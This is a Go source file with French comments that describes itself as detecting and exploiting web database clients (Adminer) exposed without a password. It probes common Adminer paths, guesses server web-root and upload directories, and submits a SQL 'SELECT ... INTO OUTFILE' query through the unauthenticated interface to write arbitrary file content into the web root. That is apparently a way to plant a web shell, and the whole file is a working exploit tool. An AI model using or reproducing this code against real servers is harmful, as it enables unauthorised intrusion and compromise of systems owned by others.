// Package pma detecte et exploite les clients SQL web exposes sans mot de passe.
package pma

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"regexp"
	"strings"
	"time"
)

// Chemins Adminer sondes.
var Chemins = []string{"/adminer.php", "/adminer/", "/adminer/index.php", "/db.php", "/adminer-5.php", "/adminer-4.php"}

var marque = regexp.MustCompile(`(?i)adminer`)
var champLogin = regexp.MustCompile(`(?i)name="auth\[username\]"`)
var champJeton = regexp.MustCompile(`(?i)name="token"\s+value="([^"]+)"`)

// Ouvert indique qu'Adminer repond sans formulaire d'authentification.
func Ouvert(corps []byte) bool {
	return len(corps) > 0 && marque.Match(corps) && !champLogin.Match(corps)
}

// Cible associe un dossier absolu a son prefixe d'URL public.
type Cible struct {
	Absolu string
	Url    string
}

// Dossiers renvoie les couples dossier public/URL plausibles.
func Dossiers(hote string) []Cible {
	label := strings.Split(hote, ".")[0]
	compact := strings.ReplaceAll(hote, ".", "")
	bases := []string{
		"/var/www/html/",
		"/var/www/" + hote + "/",
		"/var/www/vhosts/" + hote + "/httpdocs/",
		"/home/" + label + "/public_html/",
		"/home/" + hote + "/public_html/",
		"/home/" + label + "/domains/" + hote + "/public_html/",
		"/home/" + compact + "/public_html/",
	}
	cibles := make([]Cible, 0, len(bases)*3)
	for _, base := range bases {
		cibles = append(cibles, Cible{Absolu: base, Url: "/"})
		cibles = append(cibles, Cible{Absolu: base + "uploads/", Url: "/uploads/"})
		cibles = append(cibles, Cible{Absolu: base + "tmp/", Url: "/tmp/"})
	}
	return cibles
}

// echapperPrepare double les caracteres sensibles pour une chaine SQL.
func echapperPrepare(contenu []byte) string {
	texte := strings.ReplaceAll(string(contenu), `\`, `\\`)
	return strings.ReplaceAll(texte, `'`, `\'`)
}

// Ecrire tente d'ecrire le fichier dans un dossier absolu par une requete SQL.
func Ecrire(ctx context.Context, page, dossier, nom string, contenu []byte) error {
	jar, _ := cookiejar.New(nil)
	client := &http.Client{Timeout: 20 * time.Second, Jar: jar}
	visite, err := client.Get(page)
	if err != nil {
		return err
	}
	corps, _ := io.ReadAll(io.LimitReader(visite.Body, 512*1024))
	visite.Body.Close()
	if !Ouvert(corps) {
		return fmt.Errorf("adminer ferme")
	}
	jeton := ""
	if trouve := champJeton.FindSubmatch(corps); len(trouve) > 1 {
		jeton = string(trouve[1])
	}
	requete := fmt.Sprintf("SELECT '%s' INTO OUTFILE '%s%s' FIELDS ESCAPED BY ''", echapperPrepare(contenu), dossier, nom)
	formulaire := url.Values{
		"auth[driver]": {"server"},
		"sql":          {requete},
		"token":        {jeton},
	}
	demande, err := http.NewRequestWithContext(ctx, http.MethodPost, page, strings.NewReader(formulaire.Encode()))
	if err != nil {
		return err
	}
	demande.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	reponse, err := client.Do(demande)
	if err != nil {
		return err
	}
	defer reponse.Body.Close()
	texte, _ := io.ReadAll(io.LimitReader(reponse.Body, 256*1024))
	minuscule := strings.ToLower(string(texte))
	if strings.Contains(minuscule, "error") || strings.Contains(minuscule, "erreur") {
		return fmt.Errorf("requete refusee par adminer")
	}
	return nil
}
